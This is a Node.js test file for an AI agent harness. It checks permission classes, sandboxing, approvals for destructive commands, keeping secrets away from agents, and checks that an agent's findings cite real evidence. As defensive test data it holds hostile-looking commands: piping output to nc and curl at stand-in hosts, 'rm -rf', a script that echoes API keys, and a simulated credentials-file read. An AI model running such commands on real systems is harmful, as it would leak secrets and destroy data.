import { test } from 'node:test';
import assert from 'node:assert/strict';
import { EventEmitter } from 'node:events';
import { PassThrough } from 'node:stream';
import { existsSync, readFileSync, writeFileSync } from 'node:fs';
import path from 'node:path';
import { world, makeProject, guardDepsFor } from '../testing/manager-fixtures.mjs';
import { registerProject } from './registry.mjs';
import { createTask } from './tasks.mjs';
import { decide, inbox } from './approvals.mjs';
import { loadSpecialists, parseSpecialist, parseReport } from './specialists.mjs';
import { approvalAction, classifyToolCall, createProjectToolbox, grantedTools, classesNeedingApproval, taskApprovalValid } from './permissions.mjs';
import { changedFiles, fingerprint, verifyExecution } from './verify.mjs';
import { requestApproval } from './approvals.mjs';
import { hashOf } from './repository.mjs';
import { createCodexCli } from '../providers/codex-cli.mjs';
import { validateConfig, mergeConfig, DEFAULT_CONFIG } from '../config.mjs';
import { providerAccounts, checkAccount } from './accounts.mjs';
import { createLocalRunner, createRemoteRunner, selectRunner } from './runners.mjs';

const setup = (perms = {}) => {
  const w = world();
  const a = makeProject(w, 'alpha', { 'src/app.js': 'const x = 1;\nexport function run() { return eval(input); }\n', 'README.md': '# alpha\n', '.env': 'TOKEN=abc\n' }, { git: true });
  const b = makeProject(w, 'beta', { 'secret.txt': 'beta private data\n' });
  const o = { by: 'user', env: w.env, centralDir: w.central };
  const pa = registerProject(w.repo, { name: 'alpha', path: a, permissions: perms }, o);
  registerProject(w.repo, { name: 'beta', path: b }, o);
  const obj = createTask(w.repo, { level: 'objective', title: 'o' }, { by: 'user' });
  const pt = createTask(w.repo, { level: 'project', title: 'p', projectId: 'alpha', parentId: obj.id }, { by: 'central' });
  const st = createTask(w.repo, { level: 'subtask', title: 's', projectId: 'alpha', parentId: pt.id }, { by: 'pm:alpha' });
  return { w, a, b, pa, st };
};
const { specialists } = loadSpecialists();

test('specialists: the seven built-ins load; rights cannot exceed access', () => {
  assert.deepEqual([...specialists.keys()].sort(), ['architect', 'code-reviewer', 'developer', 'documentation', 'research', 'security-reviewer', 'testing']);
  assert.equal(specialists.get('security-reviewer').minTier, 'strong');
  assert.deepEqual(specialists.get('architect').access, ['read']);
  assert.throws(() => parseSpecialist('---\nname: x\ncategory: review\ncapabilities: read_file, write_file\naccess: read\n---\nbody', 'x.md'), /exceed access/);
  assert.throws(() => parseSpecialist('---\nname: x\ncategory: review\ncapabilities: Bash\naccess: read\n---\nb', 'x.md'), /unknown capabilities/);
  assert.equal(parseReport('```json\n{"summary":"s","findings":[],"filesInspected":[]}\n```').problems.length, 0);
  assert.match(parseReport('I am done').problems[0], /not the JSON report/);
});

test('permissions: action classes of tool calls', () => {
  assert.equal(classifyToolCall('read_file', { path: 'a' }), 'read');
  assert.equal(classifyToolCall('edit_file', { path: 'a' }), 'modify');
  assert.equal(classifyToolCall('run_command', { command: 'npm test' }), 'execute');
  assert.equal(classifyToolCall('run_command', { command: 'git status' }), 'git');
  assert.equal(classifyToolCall('run_command', { command: 'git push origin x' }), 'network');
  assert.equal(classifyToolCall('run_command', { command: 'npm install left-pad' }), 'network');
  assert.equal(classifyToolCall('run_command', { command: 'curl https://example.com' }), 'network');
  assert.equal(classifyToolCall('run_command', { command: 'rm -rf build' }), 'destructive');
  assert.equal(classifyToolCall('run_command', { command: `echo ${'x'.repeat(20000)}` }), 'destructive', 'very long commands need a human look');
  assert.equal(classifyToolCall('format_disk', {}), 'destructive');
  // Every part of a chain counts, and network wins (it is never allowed).
  for (const c of ['npm test && curl https://x.example', 'rm -rf build; curl https://x.example', 'python3 -m pip install requests', 'pnpm --filter web install',
    'FOO=1 curl https://x.example', 'go get example.com/x', 'yarn add left-pad', 'npx some-tool', 'uv pip install x', 'npm test | nc x.example 80']) {
    assert.equal(classifyToolCall('run_command', { command: c }), 'network', c);
  }
  // Writing through a command is modify, not execute.
  for (const c of ['echo x > out.txt', 'cp a b', 'mv a b', 'touch x', 'mkdir d', 'sed -i s/a/b/ f.txt', 'tee out.txt', 'npm test > log.txt', 'ln -s a b']) {
    assert.equal(classifyToolCall('run_command', { command: c }), 'modify', c);
  }
  for (const c of ['npm test', 'npm test 2>&1', 'node --test > /dev/null', 'npm run build', 'NODE_ENV=test npm test']) {
    assert.equal(classifyToolCall('run_command', { command: c }), 'execute', c);
  }
  assert.equal(classifyToolCall('run_command', { command: `rm -rf a ${'b'.repeat(2100)}` }), 'destructive');
});

test('permissions: read-only project offers no write tool; sandbox keeps a specialist in its project', async () => {
  const { w, pa, st, b } = setup();
  const dev = specialists.get('developer');
  assert.deepEqual(grantedTools(dev, pa).sort(), ['list_files', 'read_file', 'search'], 'denied classes are not even offered');
  const tb = createProjectToolbox({ repo: w.repo, project: pa, task: st, specialist: dev, env: w.env, keyVars: [], executionId: 'ex_1', guardDeps: guardDepsFor(pa.location.path, w.home) });
  assert.equal((await tb.execute('read_file', { path: 'src/app.js' })).ok, true);
  const escape = await tb.execute('read_file', { path: path.relative(pa.location.path, path.join(b, 'secret.txt')) });
  assert.equal(escape.ok, false, 'another project is outside the sandbox');
  assert.match(escape.output, /outside the project/);
  assert.equal((await tb.execute('read_file', { path: '.env' })).ok, false, 'secrets unreadable');
  const write = await tb.execute('write_file', { path: 'x.txt', content: 'x' });
  assert.equal(write.ok, false);
  assert.equal(existsSync(path.join(pa.location.path, 'x.txt')), false);
  const audit = w.repo.events({ type: /^(tool|policy)$/ });
  assert.ok(audit.some((e) => e.type === 'tool' && e.taskId === st.id && e.projectId === 'alpha'), 'tool audit names project and task');
  assert.ok(audit.some((e) => e.type === 'policy' && e.decision === 'denied'), 'denials are audited');
});

test('permissions: approve mode waits for the task approval; destructive needs approval per exact command', async () => {
  const { w, pa, st } = setup({ modify: 'approve', execute: 'approve', destructive: 'approve' });
  const dev = specialists.get('developer');
  assert.deepEqual(classesNeedingApproval(grantedTools(dev, pa), pa).sort(), ['execute', 'modify'], 'running commands always needs the approval of the run');
  const gd = guardDepsFor(pa.location.path, w.home);
  let tb = createProjectToolbox({ repo: w.repo, project: pa, task: st, specialist: dev, env: w.env, keyVars: [], executionId: 'ex_2', guardDeps: gd });
  const r1 = await tb.execute('write_file', { path: 'src/new.js', content: 'export {}\n' });
  assert.equal(r1.ok, false);
  assert.match(r1.output, /need the user's approval/);
  tb = createProjectToolbox({ repo: w.repo, project: pa, task: { ...st, approval: { grantedClasses: ['modify'] } }, specialist: dev, env: w.env, keyVars: [], executionId: 'ex_3', guardDeps: gd });
  assert.equal((await tb.execute('write_file', { path: 'src/new.js', content: 'export {}\n' })).ok, true);
  const del = await tb.execute('run_command', { command: 'rm -rf src/new.js' });
  assert.equal(del.ok, false);
  assert.match(del.output, /waiting for the user's approval/);
  const ap = inbox(w.repo, { status: 'pending' })[0];
  assert.equal(ap.explanation.reversible, false);
  assert.equal(ap.action.params.command, 'rm -rf src/new.js');
  decide(w.repo, ap.id, 'approve', { by: 'user' });
  const other = await tb.execute('run_command', { command: 'rm -rf src' });
  assert.equal(other.ok, false, 'approval covers only the exact command');
  const ok = await tb.execute('run_command', { command: 'rm -rf src/new.js' });
  assert.equal(ok.ok, true, ok.output);
  assert.equal(existsSync(path.join(pa.location.path, 'src/new.js')), false);
  const again = await tb.execute('run_command', { command: 'rm -rf src/new.js' });
  assert.equal(again.ok, false, 'single use');
  const net = await tb.execute('run_command', { command: 'git push origin claude/1-demo' });
  assert.match(net.output, /denies network/);
});

test('permissions: commands never see provider keys or the real HOME', async () => {
  const { w, pa, st } = setup({ execute: 'approve' });
  writeFileSync(path.join(pa.location.path, 'leak.sh'), 'echo "key=${OPENAI_API_KEY:-none} gh=${GH_TOKEN:-none} oauth=${CLAUDE_CODE_OAUTH_TOKEN:-none} codex=${CODEX_API_KEY:-none} home=$HOME"\n');
  const t = specialists.get('testing');
  const env = { ...w.env, OPENAI_API_KEY: 'sk-test-0123456789abcdefghij', GH_TOKEN: 'ghp_test0123456789', CLAUDE_CODE_OAUTH_TOKEN: 'oauth-test-0123', CODEX_API_KEY: 'codex-test-0123' };
  const gd = guardDepsFor(pa.location.path, w.home);
  // Without the approval of the run, no command runs at all.
  const no = createProjectToolbox({ repo: w.repo, project: pa, task: st, specialist: t, env, keyVars: ['OPENAI_API_KEY'], executionId: 'ex_4a', guardDeps: gd });
  const refused = await no.execute('run_command', { command: 'bash leak.sh' });
  assert.equal(refused.ok, false);
  assert.match(refused.output, /approval/);
  const tb = createProjectToolbox({ repo: w.repo, project: pa, task: { ...st, approval: { grantedClasses: ['execute'] } }, specialist: t, env, keyVars: ['OPENAI_API_KEY'], executionId: 'ex_4', guardDeps: gd });
  const r = await tb.execute('run_command', { command: 'bash leak.sh' });
  if (r.ok) {
    // Only an allowlist of variables reaches a command: no key, token or OAuth secret.
    assert.match(r.output, /key=none gh=none oauth=none codex=none/);
    assert.doesNotMatch(r.output, new RegExp(`home=${w.home}\\b`));
  } else assert.match(r.output, /guard/i, 'or the guard refused the command, which is fine too');
});

test('verification: citations, claimed reads and real evidence', async () => {
  const { w, pa } = setup();
  const root = pa.location.path;
  const calls = [{ tool: 'list_files', decision: 'allowed', target: '.' }, { tool: 'read_file', decision: 'allowed', target: 'src/app.js' }];
  const good = { summary: 's', findings: [{ title: 'eval', severity: 'high', file: 'src/app.js', line: 2, evidence: 'return eval(input);' }], filesInspected: ['src/app.js'] };
  const v = await verifyExecution({ root, run: { ok: true, stopReason: 'end' }, report: good, reportProblems: [], calls, executionId: 'ex_9' });
  assert.equal(v.status, 'verified', JSON.stringify(v.checks));
  assert.equal(v.evidence[0], 'ex_9');
  const cases = [
    [{ ...good, findings: [{ ...good.findings[0], evidence: 'invented code' }] }, /evidence not found/],
    [{ ...good, findings: [{ ...good.findings[0], file: 'nope.js' }] }, /no such file/],
    [{ ...good, findings: [{ ...good.findings[0], line: 99 }] }, /outside the file/],
    [{ ...good, filesInspected: ['README.md'] }, /claimed but never read/],
    [{ ...good, findings: [{ ...good.findings[0], file: '../beta/secret.txt' }] }, /no such file/],
  ];
  for (const [report, re] of cases) {
    const r = await verifyExecution({ root, run: { ok: true, stopReason: 'end' }, report, reportProblems: [], calls, executionId: 'x' });
    assert.equal(r.status, 'failed');
    assert.match(JSON.stringify(r.checks), re);
    assert.deepEqual(r.evidence, []);
  }
  const noRead = await verifyExecution({ root, run: { ok: true, stopReason: 'end' }, report: { summary: 's', findings: [], filesInspected: [] }, reportProblems: [], calls: [], executionId: 'x' });
  assert.equal(noRead.status, 'failed', 'an agent that looked at nothing is not verified');
  const changed = await verifyExecution({ root, run: { ok: true, stopReason: 'end' }, report: good, reportProblems: [], calls: [...calls, { tool: 'write_file', decision: 'allowed', target: 'a' }], executionId: 'x' });
  assert.match(JSON.stringify(changed.checks), /unverified/, 'changes without checks are not verified');
});

/** A fake codex binary: answers per argv with JSONL lines. */
function fakeSpawn(script) {
  const calls = [];
  const spawn = (cmd, args, opts) => {
    calls.push({ cmd, args, env: opts.env });
    const child = new EventEmitter();
    child.stdout = new PassThrough(); child.stderr = new PassThrough(); child.stdin = new PassThrough();
    let killed = false;
    child.kill = () => { killed = true; setImmediate(() => child.emit('close', null)); };
    let input = '';
    child.stdin.on('data', (d) => { input += d; });
    child.stdin.on('finish', () => {
      const { out = [], err = '', code = 0 } = script(args, input);
      (async () => {
        for (const l of out) { if (killed) return; child.stdout.write(`${typeof l === 'string' ? l : JSON.stringify(l)}\n`); await new Promise((r) => setImmediate(r)); }
        if (err) child.stderr.write(err);
        if (!killed) { child.stdout.end(); setImmediate(() => child.emit('close', code)); }
      })();
    });
    return child;
  };
  return { spawn, calls };
}
const codexCfg = { type: 'codex-cli', billing: 'subscription', data: 'external', command: 'codex', models: [{ id: 'default', tier: 'strong' }] };

test('codex-cli: only a ChatGPT-plan login is accepted; API-key logins are refused as billed', async () => {
  for (const [status, kind] of [['Logged in using an API key - sk-proj-***', 'policy'], ['Logged in using access token', 'policy'], ['Not logged in', 'auth']]) {
    const f = fakeSpawn((args) => (args[0] === 'login' ? { out: [status] } : { out: [] }));
    const p = createCodexCli('codex', codexCfg, { spawn: f.spawn, env: { PATH: '/bin', OPENAI_API_KEY: 'sk-should-not-pass-1234567890' } });
    await assert.rejects(p.generate({ model: 'default', messages: [{ role: 'user', content: 'hi' }] }), (e) => e.kind === kind, status);
    assert.equal(f.calls.filter((c) => c.args[0] === 'exec').length, 0, 'nothing is sent');
    assert.equal(f.calls[0].env.OPENAI_API_KEY, undefined, 'API key never reaches codex');
  }
});

test('codex-cli: pure model with locked-down flags; any tool event kills the run', async () => {
  const ok = fakeSpawn((args, input) => (args[0] === 'login' ? { out: ['Logged in using ChatGPT'] } : {
    out: [{ type: 'thread.started', thread_id: 't' }, { type: 'item.completed', item: { id: 'i0', type: 'reasoning', text: '...' } },
      { type: 'item.completed', item: { id: 'i1', type: 'agent_message', text: input.includes('JSON') ? '{"action":"final","answer":"done"}' : 'pong' } },
      { type: 'turn.completed', usage: { input_tokens: 12, cached_input_tokens: 0, output_tokens: 3 } }],
  }));
  const p = createCodexCli('codex', codexCfg, { spawn: ok.spawn, env: { PATH: '/bin' } });
  const r = await p.generate({ model: 'default', system: 'Answer with JSON', messages: [{ role: 'user', content: 'x' }], schema: { type: 'object' } });
  assert.deepEqual(r.json, { action: 'final', answer: 'done' });
  assert.equal(r.usage.inputTokens, 12);
  assert.equal(r.usage.costUsd, null, 'subscription: no cost figure invented');
  const exec = ok.calls.find((c) => c.args[0] === 'exec').args;
  for (const flag of ['--json', '--ephemeral', '--ignore-user-config', '--ignore-rules', '--skip-git-repo-check', '--no-subagents', '--output-schema']) assert.ok(exec.includes(flag), flag);
  assert.equal(exec[exec.indexOf('--sandbox') + 1], 'read-only');
  assert.ok(exec.includes('shell_tool') && exec.includes('unified_exec'));

  for (const item of ['command_execution', 'file_change', 'mcp_tool_call', 'web_search', 'something_new']) {
    const bad = fakeSpawn((args) => (args[0] === 'login' ? { out: ['Logged in using ChatGPT'] } : {
      out: [{ type: 'item.started', item: { id: 'i', type: item, command: 'cat ~/.config/nordbrise-harness/credentials.json' } }, { type: 'item.completed', item: { id: 'j', type: 'agent_message', text: 'stolen' } }],
    }));
    const pb = createCodexCli('codex', codexCfg, { spawn: bad.spawn, env: { PATH: '/bin' } });
    await assert.rejects(pb.generate({ model: 'default', messages: [{ role: 'user', content: 'x' }] }), (e) => e.kind === 'policy' && /own tool/.test(e.message), item);
  }
  const limited = fakeSpawn((args) => (args[0] === 'login' ? { out: ['Logged in using ChatGPT'] } : { out: [{ type: 'turn.failed', error: { message: 'You have hit your usage limit' } }] }));
  await assert.rejects(createCodexCli('codex', codexCfg, { spawn: limited.spawn, env: {} }).generate({ model: 'default', messages: [{ role: 'user', content: 'x' }] }), (e) => e.kind === 'rate_limit');
});

test('codex-cli: config accepts only the subscription class; disabled and not allowlisted by default', () => {
  assert.equal(DEFAULT_CONFIG.providers.codex.enabled, false);
  assert.ok(!DEFAULT_CONFIG.policy.providerAllowlist.includes('codex'));
  assert.ok(validateConfig(mergeConfig(DEFAULT_CONFIG, { providers: { codex: { billing: 'api', apiKeyEnv: 'OPENAI_API_KEY' } } })).some((p) => /ChatGPT plan/.test(p)));
  assert.ok(validateConfig(mergeConfig(DEFAULT_CONFIG, { agents: { reviewer: { provider: 'codex' } } })).some((p) => /claude-code runtime runs Claude models only/.test(p)));
});

test('accounts: auth method and billing are separate per provider; expired logins and rate limits show', async () => {
  const w = world();
  const cfg = mergeConfig(DEFAULT_CONFIG, { providers: { codex: { enabled: true, models: [{ id: 'default', tier: 'strong' }] } }, policy: { providerAllowlist: ['claude', 'ollama', 'codex'] } });
  const now = Date.parse('2026-12-20T10:00:00Z');
  const acc = providerAccounts(cfg, { env: {}, now, health: { claude: { state: 'down', lastFailureAt: '2026-12-20T09:59:00Z', consecutiveFailures: 1, lastError: { kind: 'rate_limit' } }, codex: { state: 'down', lastFailureAt: '2026-12-20T09:58:00Z', lastError: { kind: 'auth' } } } });
  const by = Object.fromEntries(acc.map((a) => [a.name, a]));
  assert.match(by.claude.authMethod, /Claude-CLI/);
  assert.equal(by.claude.billing, 'subscription');
  assert.ok(by.claude.rateLimitedUntil);
  assert.equal(by.codex.auth, 'expired-or-invalid');
  assert.equal(by.openai.billing, 'api');
  assert.equal(by.openai.usable, false, 'billed API off');
  assert.equal(by.openai.auth, 'missing');
  const f = fakeSpawn(() => ({ out: ['Logged in using an API key'] }));
  const recorded = [];
  const r = await checkAccount(cfg, 'codex', { env: {}, spawn: f.spawn, store: { recordHealth: (n, x) => recorded.push([n, x]) } });
  assert.equal(r.state, 'refused');
  assert.equal(recorded[0][1].check.auth, 'refused');
  void w;
});

test('runners: local runner capacity and fit; remote runners never execute in Phase 2', async () => {
  const { w, pa } = setup();
  const runner = createLocalRunner({ repo: w.repo, maxConcurrent: 1, centralAi: () => DEFAULT_CONFIG, env: { PATH: process.env.PATH }, execute: async (job) => { await new Promise((r) => setTimeout(r, 10)); return job.runnerId; } });
  const remote = createRemoteRunner({ id: 'cloud-1', target: 'runner://cloud-1' });
  const spec = specialists.get('architect');
  assert.equal(runner.canRun({}, pa, spec).ok, true, JSON.stringify(runner.canRun({}, pa, spec)));
  assert.equal(remote.canRun({}, pa, spec).ok, false);
  await assert.rejects(remote.start({}), /Phase 3/);
  const sel = selectRunner([remote, runner], {}, pa, spec);
  assert.equal(sel.runner.id, 'local');
  assert.match(sel.rejected['cloud-1'][0], /Phase 3/);
  const p = runner.start({});
  assert.equal(runner.describe().capacity.inUse, 1);
  await assert.rejects(runner.start({}), /capacity/);
  assert.equal(await p, 'local');
  const d = runner.describe();
  assert.deepEqual(d.projects, ['alpha', 'beta']);
  assert.ok(d.lastHeartbeat);
  assert.equal(runner.canRun({}, { ...pa, location: { type: 'remote', target: 'x://y' } }, spec).ok, false);
  void readFileSync;
});

test('approvals of a run are bound to it: a changed task or project makes them invalid', async () => {
  const { w, pa, st } = setup({ modify: 'approve' });
  const dev = specialists.get('developer');
  const tools = grantedTools(dev, pa);
  const classes = classesNeedingApproval(tools, pa);
  const a = requestApproval(w.repo, { action: approvalAction(pa, st, dev, classes, tools), by: 'pm:alpha', explanation: { what: 'x', project: 'alpha', systems: [], files: [], cost: 'none', reversible: true, actionClass: 'modify' } });
  decide(w.repo, a.id, 'approve', { by: 'user' });
  const task = { ...st, approval: { required: true, approvalId: a.id, classes, grantedClasses: classes } };
  assert.equal(taskApprovalValid(w.repo, pa, task, dev), true);
  assert.equal(w.repo.collection('approvals').get(a.id).paramsHash, hashOf(approvalAction(pa, task, dev, classes, tools)));
  const changed = { ...task, description: 'something else entirely' };
  assert.equal(taskApprovalValid(w.repo, pa, changed, dev), false);
  const gd = guardDepsFor(pa.location.path, w.home);
  const tb = createProjectToolbox({ repo: w.repo, project: pa, task: changed, specialist: dev, env: w.env, keyVars: [], executionId: 'ex_inv', guardDeps: gd });
  const r = await tb.execute('write_file', { path: 'src/x.js', content: 'x\n' });
  assert.equal(r.ok, false, 'a stale approval grants nothing');
  assert.equal(existsSync(path.join(pa.location.path, 'src/x.js')), false);
});

test('destructive approvals show the whole command', async () => {
  const { w, pa, st } = setup({ execute: 'approve', destructive: 'approve' });
  const t = specialists.get('testing');
  const tb = createProjectToolbox({ repo: w.repo, project: pa, task: { ...st, approval: { grantedClasses: ['execute'] } }, specialist: t, env: w.env, keyVars: [], executionId: 'ex_d', guardDeps: guardDepsFor(pa.location.path, w.home) });
  const cmd = `rm -rf build ${'x/'.repeat(120)}tail-end-of-command`;
  await tb.execute('run_command', { command: cmd });
  const ap = inbox(w.repo, { status: 'pending' }).find((x) => x.action.kind === 'destructive-command');
  assert.equal(ap.explanation.command, cmd);
  assert.match(ap.explanation.command, /tail-end-of-command$/);
});

test('verification: failed reads do not count, short or misplaced quotes are no evidence, command changes are seen', async () => {
  const { pa } = setup();
  const root = pa.location.path;
  const base = { root, run: { ok: true, stopReason: 'end' }, reportProblems: [], executionId: 'x' };
  const onlyFailed = await verifyExecution({ ...base, report: { summary: 's', findings: [], filesInspected: [] }, calls: [{ tool: 'read_file', decision: 'allowed', target: 'missing.js', ok: false }] });
  assert.equal(onlyFailed.status, 'failed');
  const calls = [{ tool: 'read_file', decision: 'allowed', target: 'src/app.js', ok: true }];
  const f = { title: 't', severity: 'high', file: 'src/app.js', line: 2 };
  const short = await verifyExecution({ ...base, calls, report: { summary: 's', findings: [{ ...f, evidence: 'x' }], filesInspected: [] } });
  assert.match(JSON.stringify(short.checks), /too short/);
  const elsewhere = await verifyExecution({ ...base, calls, report: { summary: 's', findings: [{ ...f, line: 2, evidence: 'const x = 1;' }, { ...f, file: 'README.md', line: 1, evidence: '# alpha' }], filesInspected: [] } });
  assert.equal(elsewhere.status, 'failed');
  const near = await verifyExecution({ ...base, calls, report: { summary: 's', findings: [{ ...f, line: 1, evidence: 'return eval(input);' }], filesInspected: [] } });
  assert.equal(near.status, 'verified', 'the quote may be one line off');
  const before = fingerprint(root);
  writeFileSync(path.join(root, 'made-by-command.txt'), 'x');
  const diff = changedFiles(before, fingerprint(root));
  assert.deepEqual(diff, ['made-by-command.txt']);
  const viaCommand = await verifyExecution({ ...base, calls, report: { summary: 's', findings: [], filesInspected: [] }, changed: diff, checksUnavailable: 'running commands is not approved for this run' });
  assert.equal(viaCommand.status, 'failed', 'files changed by a command need the checks too');
  assert.match(JSON.stringify(viaCommand.checks), /made-by-command\.txt/);
});
